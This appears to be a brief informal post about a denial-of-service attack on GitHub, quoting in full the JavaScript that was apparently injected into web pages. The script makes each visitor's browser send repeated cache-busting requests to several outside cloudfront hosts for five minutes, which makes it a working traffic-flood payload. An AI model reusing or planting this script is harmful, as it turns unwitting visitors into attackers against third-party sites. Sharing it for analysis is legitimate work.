
very interesting about the attack against github.

https://drive.google.com/a/aftership.net/file/d/0ByrxblDXR_yqeUNZYU5WcjFCbXM/view?pli=1

js code injected:
```
document.write("<script src='http://libs.baidu.com/jquery/2.0.0/jquery.min.js'><\/script>"); 
!window.jQuery && document.write("<script src='http://code.jquery.com/jquery-latest.js'><\/script>"); 
startime = new Date().getTime(); 
var count = 0; 

function unixtime() { 
	var dt = new Date(); 
	var ux = Date.UTC(dt.getFullYear(), dt.getMonth(), dt.getDay(), dt.getHours(), dt.getMinutes(), dt.getSeconds()) / 1000; 
	return ux; 
} 

url_array = new Array("https://d117ucqx7my6vj.cloudfront.net", "https://d14qqseh1jha6e.cloudfront.net", 
"https://d18yee9du95yb4.cloudfront.net", "https://d19r410x06nzy6.cloudfront.net", "https://d1blw6ybvy6vm2.cloudfront.net") 
NUM = url_array.length; 

function r_send2() { 
	var x = unixtime() % NUM; 
	var url = url_array[x]; 
	get(url); 
} 

function get(myurl) { 
	var ping; 
	$.ajax({ 
		url: myurl + "?" + unixtime(), 
 		dataType: "text", 
		timeout: 10000, 
 		cache: true, 
 		beforeSend: function() { 
			requestTime = new Date().getTime(); 
		}, 
		complete: function() { 
 			responseTime = new Date().getTime(); 
 			ping = Math.floor(responseTime - requestTime); 
 			if (responseTime - startime < 300000) { 
 				r_send(ping); 
				count = count + 1; 
 			} 
 		} 
 	}); 
} 

function r_send(ping) { 
	setTimeout("r_send2()", ping); 
} 

setTimeout("r_send2()", 2000);
```